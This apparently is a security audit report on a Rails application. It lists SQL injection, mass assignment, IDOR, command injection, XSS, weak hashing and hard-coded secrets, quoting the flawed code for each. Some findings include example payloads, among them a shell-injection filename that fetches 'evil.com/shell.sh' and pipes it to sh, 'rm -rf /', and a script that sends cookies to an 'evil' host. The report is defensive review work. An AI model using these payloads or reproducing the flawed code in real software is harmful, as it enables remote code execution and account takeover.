aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa

## app/controllers/users_controller.rb

### [CRITICAL] SQL injection in user lookup via string interpolation
- **File**: `app/controllers/users_controller.rb:29`
- **CWE**: CWE-89
- **Evidence**:
```ruby
user = User.where("id = '#{params[:user][:id]}'")[0]
```
- **Explanation**: `params[:user][:id]` is concatenated directly into a raw SQL string. An attacker can submit e.g. `user[id]=1' OR '1'='1` (or a UNION/subselect payload) to read or manipulate arbitrary rows, bypassing the intended single-record lookup. Combined with the `update` action, this can be used to read other users' data or to craft queries that affect the update path.

### [HIGH] Mass assignment of privileged attributes at signup
- **File**: `app/controllers/users_controller.rb:50`
- **CWE**: CWE-915
- **Evidence**:
```ruby
def user_params
  params.require(:user).permit!
end
```
- **Explanation**: `permit!` allows every attribute passed in the `user` payload to be assigned, including `admin`, `role`, `password_digest`, `confirmed_at`, etc. Since `create` (and the `new` form) are reachable without authentication (`skip_before_action :authenticated, only: [:new, :create]`), an unauthenticated attacker can register an account with `admin: true` (or any other privileged/trusted flag) and gain administrative access.

### [HIGH] Privilege escalation via permitted `:admin` attribute in update
- **File**: `app/controllers/users_controller.rb:55`
- **CWE**: CWE-915
- **Evidence**:
```ruby
def user_params_without_password
  params.require(:user).permit(:email, :admin, :first_name, :last_name)
end
```
- **Explanation**: `:admin` is explicitly permitted and applied via `user.update(...)` in `update`. Any authenticated user can submit `user[admin]=true` and become an administrator.

### [HIGH] Broken access control / IDOR in `update` — any user can be modified by arbitrary id
- **File**: `app/controllers/users_controller.rb:29`
- **CWE**: CWE-639
- **Evidence**:
```ruby
user = User.where("id = '#{params[:user][:id]}'")[0]

if user
  user.update(user_params_without_password)
  if params[:user][:password].present? && (params[:user][:password] == params[:user][:password_confirmation])
    user.password = params[:user][:password]
  end
  message = true if user.save!
```
- **Explanation**: The target user is resolved solely from `params[:user][:id]`, never checked against `current_user`. An authenticated attacker can pass another user's id and overwrite that user's `email`, `first_name`, `last_name`, `admin` flag, and — because password is assigned from the same payload — change that user's password (account takeover). The redirect target uses `current_user.id`, but the mutation applies to the attacker-supplied id.

### [MEDIUM] Password change applied without authentication context / no current-password verification
- **File**: `app/controllers/users_controller.rb:33`
- **CWE**: CWE-640
- **Evidence**:
```ruby
if params[:user][:password].present? && (params[:user][:password] == params[:user][:password_confirmation])
  user.password = params[:user][:password]
end
```
- **Explanation**: The password is changed solely based on the confirmation field matching, with no verification of the current password and no check that the target user is the caller. In combination with the IDOR above, an attacker can reset any user's password. Even for the legitimate user, there is no current-password check, so a hijacked session or request can silently change credentials.

## app/controllers/work_info_controller.rb

### [HIGH] Broken access control / IDOR in `WorkInfoController#index` — no ownership check on `user_id`
- **File**: `app/controllers/work_info_controller.rb:4`
- **CWE**: CWE-639
- **Evidence**:
```
    @user = User.find_by(id: params[:user_id])
    if !(@user) || @user.admin
      flash[:error] = "Sorry, no user with that user id exists"
      redirect_to home_dashboard_index_path
    end
```
- **Explanation**: The action loads a user purely from the attacker-controlled `params[:user_id]` and only rejects the request when the user doesn't exist or is an admin. There is no check that the current (authenticated) user is the same user referenced by `user_id`, nor any role-based authorization rule permitting access to that record. As a result, any authenticated user can pass any other non-admin user's id (e.g., by changing the `user_id` parameter or enumerating sequential ids) and render the work-info view for that victim, exposing their work information. The only thing keeping admin accounts out is the explicit admin check, which does not protect ordinary users' data. The fix is to authorize the request against the current user (e.g., `@user = current_user` or an explicit ownership/permission check) and deny access otherwise, rather than relying on a denylist of admins.

## app/models/benefits.rb

### [CRITICAL] Shell command injection in backup routine
- **File**: `app/models/benefits.rb:15`
- **CWE**: CWE-78
- **Evidence**:
```
system("cp #{full_file_name} #{data_path}/bak#{Time.zone.now.to_i}_#{file.original_filename}")
```
- **Explanation**: `file.original_filename` (attacker-controlled, e.g. from a multipart upload) is interpolated directly into a shell command string passed to `system`. An attacker can supply a filename such as `x; rm -rf / #` or `$(curl evil.com/shell.sh|sh)` and achieve arbitrary command execution as the application process, when the `backup` path is triggered. The same value is also concatenated into `full_file_name` (line 6), so the injection is present in both arguments.

### [HIGH] Path traversal in file upload handling
- **File**: `app/models/benefits.rb:6`
- **CWE**: CWE-22
- **Evidence**:
```
full_file_name = "#{data_path}/#{file.original_filename}"
f = File.open(full_file_name, "wb+")
```
- **Explanation**: `file.original_filename` is used unsanitized in a path joined under `public/data`. A filename containing `../` (e.g. `../../config/database.yml` or `../../app/models/benefits.rb`) causes `File.open` to write attacker-controlled content outside the intended directory — arbitrary file write with the app's privileges (overwriting config, code, or other files). Additionally, because the file is written under `public/`, uploaded content is served directly to anyone who knows the URL, which can expose sensitive data if the upload is meant to be private.

_No vulnerabilities found._

## app/models/user.rb

### [HIGH] Unsalted MD5 password hashing
- **File**: `app/models/user.rb:55`
- **CWE**: CWE-327 (Use of a Broken or Risky Cryptographic Algorithm) / CWE-916
- **Evidence**:
```
  def hash_password
    if will_save_change_to_password?
      self.password = Digest::MD5.hexdigest(self.password)
    end
  end
```
and `app/models/user.rb:45`:
```
      if user.password == Digest::MD5.hexdigest(password)
```
- **Explanation**: Passwords are stored as unsalted MD5 hex digests. MD5 is fast and cryptographically broken, so an attacker with read access to the `users` table (or via any leak of the digest) can crack stored passwords in seconds using rainbow tables/GPU brute force. There is no salt, no key stretching (e.g., bcrypt/Argon2), and no pepper. The same weak scheme is used at verification time in `authenticate`. This is a critical-class failure for credential storage.

### [MEDIUM] Authentication token derived from user ID instead of random secret
- **File**: `app/models/user.rb:61`
- **CWE**: CWE-330 (Use of Insufficiently Random Values)
- **Evidence**:
```
    def generate_token(column)
      loop do
        self[column] = Encryption.encrypt_sensitive_value(self.id)
        break unless User.exists?(column => self[column])
      end

      self.save!
    end
```
- **Explanation**: The `auth_token` is a deterministic function of the sequential `id` (encrypted), not a cryptographically random value. If `Encryption.encrypt_sensitive_value` is deterministic (fixed key/IV, common for "sensitive value" helpers), tokens are enumerable/predictable: an attacker who observes one token or knows the scheme can derive tokens for other users and forge authenticated requests. Even with random IV, the token carries no independent entropy and is not safe as a bearer credential. Tokens should be `SecureRandom.urlsafe_base64(...)` or similar.

### [LOW] Account enumeration via exception messages
- **File**: `app/models/user.rb:44`
- **CWE**: CWE-204 (Observable Response Discrepancy)
- **Evidence**:
```
      raise "#{email} doesn't exist!" if !(user)
```
- **Explanation**: `authenticate` raises a distinct exception ("doesn't exist!") for unknown emails versus "Incorrect Password!" for known ones. If this exception is surfaced to clients (or logged/observed), an attacker can enumerate valid email addresses and confirm which accounts exist. Uniform failure responses should be used instead.

### [LOW] Weak password policy (minimum 6 characters)
- **File**: `app/models/user.rb:7`
- **CWE**: CWE-521 (Weak Password Requirements)
- **Evidence**:
```
    validates :password, presence: true,
                         confirmation: true,
                         length: {within: 6..40},
```
- **Explanation**: A minimum of 6 characters combined with unsalted MD5 storage makes passwords trivially guessable. Minimum length should be raised (and complexity/strength checks added) alongside a proper password hash.

## app/models/work_info.rb

### [HIGH] SSN stored in plaintext because encryption callback is disabled
- **File**: `app/models/work_info.rb:5`
- **CWE**: CWE-312
- **Evidence**:
```
    #before_save :encrypt_ssn
```
- **Explanation**: The `before_save :encrypt_ssn` hook is commented out, so `encrypt_ssn` is never invoked automatically. The `SSN` attribute is therefore persisted to the database in plaintext (the model only zeroes it out inside `encrypt_ssn`, which is dead code as shipped). Anyone with read access to the `work_infos` table (or via a SQL injection / backup exposure) obtains unencrypted Social Security Numbers. The sensitive plaintext field should be either encrypted on save or the column should be dropped/replaced entirely.

### [HIGH] AES-256-CBC used without integrity protection (no MAC/HMAC)
- **File**: `app/models/work_info.rb:12`
- **CWE**: CWE-327
- **Evidence**:
```
    def encrypt_ssn
      aes = OpenSSL::Cipher.new(cipher_type)
      aes.encrypt
      aes.key = key[0..31]
      aes.iv = iv if iv != nil
      self.encrypted_ssn = aes.update(self.SSN) + aes.final
      self.SSN = nil
    end

    def decrypt_ssn
      aes = OpenSSL::Cipher.new(cipher_type)
      aes.decrypt
      aes.key = key[0..31]
      aes.iv = iv if iv != nil
      aes.update(self.encrypted_ssn) + aes.final
    end
```
- **Explanation**: Ciphertext is produced and consumed with `aes-256-cbc` and no authentication tag. `decrypt_ssn` performs no verification before returning the plaintext, so a tampered `encrypted_ssn` (e.g., modified in the database or via a write primitive) is decrypted without detection. CBC is malleable: an attacker can flip bits in the ciphertext to flip corresponding bits in the decrypted plaintext, and padding-error behavior can be used as a padding-oracle oracle to recover plaintext bytes. Sensitive PII (SSN) should use an authenticated mode (e.g., `aes-256-gcm`) or an explicit HMAC over the ciphertext.

### [MEDIUM] Reusable IV per user with CBC (IV reuse)
- **File**: `app/models/work_info.rb:34`
- **CWE**: CWE-327
- **Evidence**:
```
    def iv
      raise "No IV for this User" unless self.key_management.try(:iv).present?
      self.key_management.iv
    end
```
- **Explanation**: The IV is read from a single `key_management` record and reused for every encryption of that user's SSN. With the same key and the same IV, CBC leaks the XOR of the two plaintexts (`P1 ^ P2`), and since SSNs share a rigid format, the leakage is highly structured. The IV must be unique per encryption (fresh random IV stored alongside the ciphertext, or an AEAD mode that handles this internally).

### [LOW] Plaintext SSN attribute retained in memory / returned by `last_four` path
- **File**: `app/models/work_info.rb:8`
- **CWE**: CWE-200
- **Evidence**:
```
    def last_four
      "***-**-" << self.decrypt_ssn[-4, 4]
    end
```
- **Explanation**: `last_four` decrypts the full SSN on every call just to render the last four digits, pulling the complete sensitive value into memory and any logs/traces that capture the return value or intermediate values. This is not a direct exploit, but it widens the exposure of the decrypted secret and should be avoided (e.g., store only the last four digits or use a separate non-reversible representation).

_No vulnerabilities found._

## app/views/layouts/shared/_header.html.erb

### [HIGH] Stored/Reflected XSS via `html_safe` on user-controlled `first_name`
- **File**: `app/views/layouts/shared/_header.html.erb:47`
- **CWE**: CWE-79
- **Evidence**:
```erb
<span class="text-dark"><%= current_user.first_name.html_safe %></span>
```
- **Explanation**: `first_name` is attacker-controlled input (set at signup/profile update). Calling `.html_safe` marks the string as safe and disables Rails' automatic HTML escaping, so any HTML/JavaScript in the name is rendered verbatim into the authenticated header on every page. An attacker who sets their first name to e.g. `<script>fetch('https://evil/'+document.cookie)</script>` or an event-handler payload (`<img src=x onerror=...>`) executes arbitrary JavaScript in the session context of any user who views the page. This can be used to steal session cookies/tokens, perform actions as the victim, or deface the app. The fix is to remove `.html_safe` and let the default escaping apply (or use `<%= h current_user.first_name %>`).

## app/views/sessions/new.html.erb

### [HIGH] DOM-based XSS via URL hash parameter
- **File**: `app/views/sessions/new.html.erb:89`
- **CWE**: CWE-79
- **Evidence**:
```
  var hashParam = location.hash.split("#")[1];
  if (hashParam) {
    var paramName = hashParam.split('=')[0];
    var paramValue = decodeURIComponent(hashParam.split('=')[1]);
    // VULNERABLE: Directly writing user input to DOM
    document.write("<div class='alert alert-info mt-3'>" + paramValue + "</div>");
  }
```
- **Explanation**: The value after `#` in the URL is taken from `location.hash`, URL-decoded, and written to the page via `document.write` with no sanitization or encoding. Because the script runs during initial page parsing, injected markup is parsed as live HTML and executes. An attacker can craft a link such as `/login#foo=<script>alert(document.cookie)</script>` (or an `<img onerror=...>` payload) and send it to a victim; when the victim opens the link, the payload runs in the victim's browser in the login page's origin. Since the login form (including the password field) is present in the same page, the payload can read the victim's credentials, exfiltrate them, or perform actions as the victim.

### [MEDIUM] Unvalidated hidden `url` field enabling open redirect
- **File**: `app/views/sessions/new.html.erb:39`
- **CWE**: CWE-601
- **Evidence**:
```
<%= hidden_field_tag :url, @url %>
```
- **Explanation**: The form carries an attacker-controllable `url` value (`@url`, typically derived from a redirect/return-to parameter) into the login POST with no validation or allowlist. If the controller honors this field for the post-login redirect (the standard pattern for this field), an attacker can craft a login URL with a `url` pointing to an external phishing site and get the victim redirected to it after a successful login, enabling credential phishing. The value itself is HTML-escaped by `hidden_field_tag`, so the risk is the redirect target, not markup injection; exploitability depends on the controller's redirect handling, which is not shown.

## config/initializers/constants.rb

### [HIGH] Hard-coded access token salt committed to source control
- **File**: `config/initializers/constants.rb:2`
- **CWE**: CWE-798
- **Evidence**:
```
ACCESS_TOKEN_SALT = "S4828341189aefiasd#ASDF"
```
- **Explanation**: The token-signing/derivation salt is hardcoded in a checked-in initializer, so it is readable by anyone with repository access (and any leaked clone, CI artifact, or public mirror). An attacker who obtains this value can recompute the same token signatures/derived values as the legitimate application, forging or replaying access tokens and bypassing authentication. It must be injected from an environment variable or secrets manager, and rotated if the repository is ever exposed.

### [MEDIUM] Hard-coded cryptographic IV reused across encryptions
- **File**: `config/initializers/constants.rb:4`
- **CWE**: CWE-329
- **Evidence**:
```
RG_IV = "PPKLKAJDKGHALDJL482823458028"
```
- **Explanation**: A fixed initialization vector is baked into source and will be reused for every encryption under the same key. For block-cipher modes such as CBC, IV reuse leaks plaintext equality and enables pattern/known-plaintext attacks against ciphertext. IVs must be randomly generated per operation and stored alongside the ciphertext, not hardcoded.

## config/initializers/key.rb

### [MEDIUM] Hardcoded encryption key in source code
- **File**: `config/initializers/key.rb:16`
- **CWE**: CWE-798 (Use of Hard-coded Credentials)
- **Evidence**:
```
  else
